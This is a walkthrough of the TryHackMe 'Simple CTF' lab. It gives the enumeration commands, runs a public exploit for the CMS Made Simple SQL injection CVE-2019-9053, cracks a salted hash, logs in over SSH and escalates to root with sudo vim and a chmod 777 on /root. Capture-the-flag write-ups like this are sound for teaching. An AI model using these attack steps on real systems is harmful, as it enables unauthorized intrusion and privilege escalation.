# [Simple CTF](https://tryhackme.com/room/easyctf)

## Q: 'How many services are running under port 1000?'

I'll use `nmap` to scan ports 1-999:

```
nmap $IP -p-999 -T5
```

```
PORT   STATE SERVICE
21/tcp open  ftp
80/tcp open  http
```

The answer is 2.

## Q: 'What is running on the higher port?'

The answer isn't 'http'. It's 3 letters according to the answer box. Perhaps they mean a port above 999. In that case, I'll use `nmap` again:

```
nmap $IP -p 1000- -T5 --verbose
```

```
PORT     STATE SERVICE
2222/tcp open  EtherNetIP-1
```

```
nmap $IP -p 2222 -sV
```

```

PORT     STATE SERVICE VERSION
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

It looks like SSH is running on this port. Therefore, the answer is 'SSH'.

## Q: 'What's the CVE you're using against the application?'

This question is likely talking about whatever is running on port 80.

Let's enumerate with `gobuster`:

```
gobuster dir -u http://$IP -w ./wordlists/dirb/common.txt
```

```
.htaccess            (Status: 403) [Size: 297]
.hta                 (Status: 403) [Size: 292]
.htpasswd            (Status: 403) [Size: 297]
index.html           (Status: 200) [Size: 11321]
robots.txt           (Status: 200) [Size: 929]
server-status        (Status: 403) [Size: 301]
simple               (Status: 301) [Size: 315]
```

We've seen `index.html`. Let's take a look at `robots.txt`... there is nothing interesting.

Now let's visit `/simple`. We are greeted by a homepage for an application called 'CMS Made Simple'. Scrolling to the bottom, we can see it is version 2.2.8.

Let's enumerate further:

```
gobuster dir -u http://$IP/simple -w ./wordlists/dirb/common.txt
```

The interesting lines from the output are below:

```
admin                (Status: 301) [Size: 321] [--> http://10.113.167.82/simple/admin/]
assets               (Status: 301) [Size: 322] [--> http://10.113.167.82/simple/assets/]
doc                  (Status: 301) [Size: 319] [--> http://10.113.167.82/simple/doc/]
index.php            (Status: 200) [Size: 19993]
lib                  (Status: 301) [Size: 319] [--> http://10.113.167.82/simple/lib/]
modules              (Status: 301) [Size: 323] [--> http://10.113.167.82/simple/modules/]
tmp                  (Status: 301) [Size: 319] [--> http://10.113.167.82/simple/tmp/]
uploads              (Status: 301) [Size: 323] [--> http://10.113.167.82/simple/uploads/]
```

Let's follow the hint in the question and search for a CVE on Google for this service and version. [Here](https://nvd.nist.gov/vuln/detail/CVE-2019-9053) it is.

The webpage describes a time-based SQL injection that is made possible by the 'News' module through a crafted URL. The homepage we just saw did indeed describe such a module as being enabled.

Therefore, the answer indeed is 'CVE-2019-9053'.

## Q: 'To what kind of vulnerability is the application vulnerable?'

The answer is 'SQLi'.

## Q: 'What's the password?'

On [this page](https://nvd.nist.gov/vuln/detail/CVE-2019-9053), there are two URL references to exploits:

- [This exploit](https://www.exploit-db.com/exploits/46635) is for an older version of Python.
- [This exploit](https://github.com/Perseus99999/CVE-2019-9053-working-/blob/main/exploit.py) is a newer working version of it.

I downloaded that last exploit and executed it:

```
python3 exploit.py -u http://$IP/simple
```

```
[+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: admin@admin.com
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
```

So we have a username, a salt, and a salted password hash. Let's see what kind of hash this is:

```
hashid 0c01f4468bd75d7a84c7eb73846e8d96
```

```
Analyzing '0c01f4468bd75d7a84c7eb73846e8d96'
[+] MD2
[+] MD5
...
```

This is likely an MD5 hash digest.

To crack it, I'm going to use [this web app](https://www.dcode.fr/md5-hash), providing it with the hash and the salt (using the 'salt prefixed MD5' option).

We successfully get the password from the output, answering the question.

## Q: 'Where can you login with the details obtained?'

Let's navigate to `/simple/admin` and see if there is a login page. There is indeed.

I try our username 'admin' and recently discovered password, but this does not work. The answer box for this question expects a 3-letter answer, so this is not surprising.

Perhaps it's SSH? I try to `ssh` into the machine:

```
ssh mitch@$IP -p 2222
```

I enter the password from earlier when prompted.

```
Last login: Mon Aug 19 18:13:41 2019 from 192.168.0.190
$
```

The login is successful. The answer is indeed 'SSH'.

## Q: 'What's the user flag?'

```
$ ls -al
total 36
drwxr-x--- 3 mitch mitch 4096 aug 19  2019 .
drwxr-xr-x 4 root  root  4096 aug 17  2019 ..
-rw------- 1 mitch mitch  178 aug 17  2019 .bash_history
-rw-r--r-- 1 mitch mitch  220 sep  1  2015 .bash_logout
-rw-r--r-- 1 mitch mitch 3771 sep  1  2015 .bashrc
drwx------ 2 mitch mitch 4096 aug 19  2019 .cache
-rw-r--r-- 1 mitch mitch  655 mai 16  2017 .profile
-rw-rw-r-- 1 mitch mitch   19 aug 17  2019 user.txt
-rw------- 1 mitch mitch  515 aug 17  2019 .viminfo
$ cat user.txt
```

We find a file, `user.txt`, in Mitch's home directory, containing the flag.

## Q: 'Is there any other user in the home directory? What's its name?'

We can check this with a simple `ls`:

```
$ ls /home
mitch  sunbath
```

The answer is 'sunbath'.

## Q: 'What can you leverage to spawn a privileged shell?'

Let's see what we can run with `sudo`:

```
$ sudo -l
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```

It appears that we can run `vim` as `root`. The answer to this question is certainly 'vim'.

## Q: 'What's the root flag?'

So, let's do that.

```
sudo vim
```

We would expect the root flag to be inside of `/root`.
Therefore, let's execute a shell command (as root) inside of Vim to allow anyone to read, write, and execute files inside of `/root`:

```
:!chmod -R 777 /root

Press ENTER or type command to continue
```

Now, we can look inside:

```
$ cd /root
$ ls -al
total 28
drwxrwxrwx  4 root root 4096 aug 17  2019 .
drwxr-xr-x 23 root root 4096 aug 19  2019 ..
-rwxrwxrwx  1 root root 3106 oct 22  2015 .bashrc
drwxrwxrwx  2 root root 4096 aug 17  2019 .cache
drwxrwxrwx  2 root root 4096 aug 17  2019 .nano
-rwxrwxrwx  1 root root  148 aug 17  2015 .profile
-rwxrwxrwx  1 root root   24 aug 17  2019 root.txt
$ cat root.txt
```

Inside of `/root/root.txt` is the final flag.
